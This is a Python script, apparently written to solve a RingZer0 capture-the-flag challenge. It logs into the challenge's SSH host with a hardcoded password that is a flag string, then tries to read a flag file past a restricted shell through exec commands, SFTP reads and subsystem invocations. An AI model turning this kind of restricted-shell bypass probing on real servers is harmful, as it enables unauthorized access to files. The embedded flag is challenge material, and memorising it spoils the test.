#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    return client


def read_channel(chan, seconds=3.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.4
        while chan.recv_stderr_ready():
            chunks.append(chan.recv_stderr(8192).decode("utf-8", "replace"))
            end = time.time() + 0.4
        if chan.exit_status_ready():
            break
        time.sleep(0.05)
    status = chan.recv_exit_status() if chan.exit_status_ready() else None
    return status, "".join(chunks)


def try_exec(command):
    client = connect()
    chan = client.get_transport().open_session()
    chan.exec_command(command)
    status, out = read_channel(chan, 5.0)
    chan.close()
    client.close()
    return status, out


def try_sftp(path):
    client = connect()
    try:
        sftp = client.open_sftp()
        try:
            data = sftp.file(path, "r").read(256)
            return "ok", data.decode("utf-8", "replace")
        finally:
            sftp.close()
    except Exception as exc:
        return type(exc).__name__, str(exc)
    finally:
        client.close()


def try_subsystem(name):
    client = connect()
    chan = client.get_transport().open_session()
    try:
        chan.invoke_subsystem(name)
        status, out = read_channel(chan, 4.0)
        return status, out
    except Exception as exc:
        return type(exc).__name__, str(exc)
    finally:
        chan.close()
        client.close()


def main():
    commands = [
        "id",
        "pwd",
        "cat flag.txt",
        "cat /home/level6/flag.txt",
        "/bin/cat /home/level6/flag.txt",
        "sh -c 'cat /home/level6/flag.txt'",
    ]
    for cmd in commands:
        status, out = try_exec(cmd)
        print(f"EXEC {cmd!r} status={status} out={out!r}")
    for path in ["flag.txt", "/home/level6/flag.txt", "/home/level6/A", "."]:
        kind, data = try_sftp(path)
        print(f"SFTP {path!r} kind={kind} data={data!r}")
    for name in ["sftp", "scp", "shell"]:
        status, out = try_subsystem(name)
        print(f"SUBSYSTEM {name!r} status={status!r} out={out!r}")


if __name__ == "__main__":
    main()
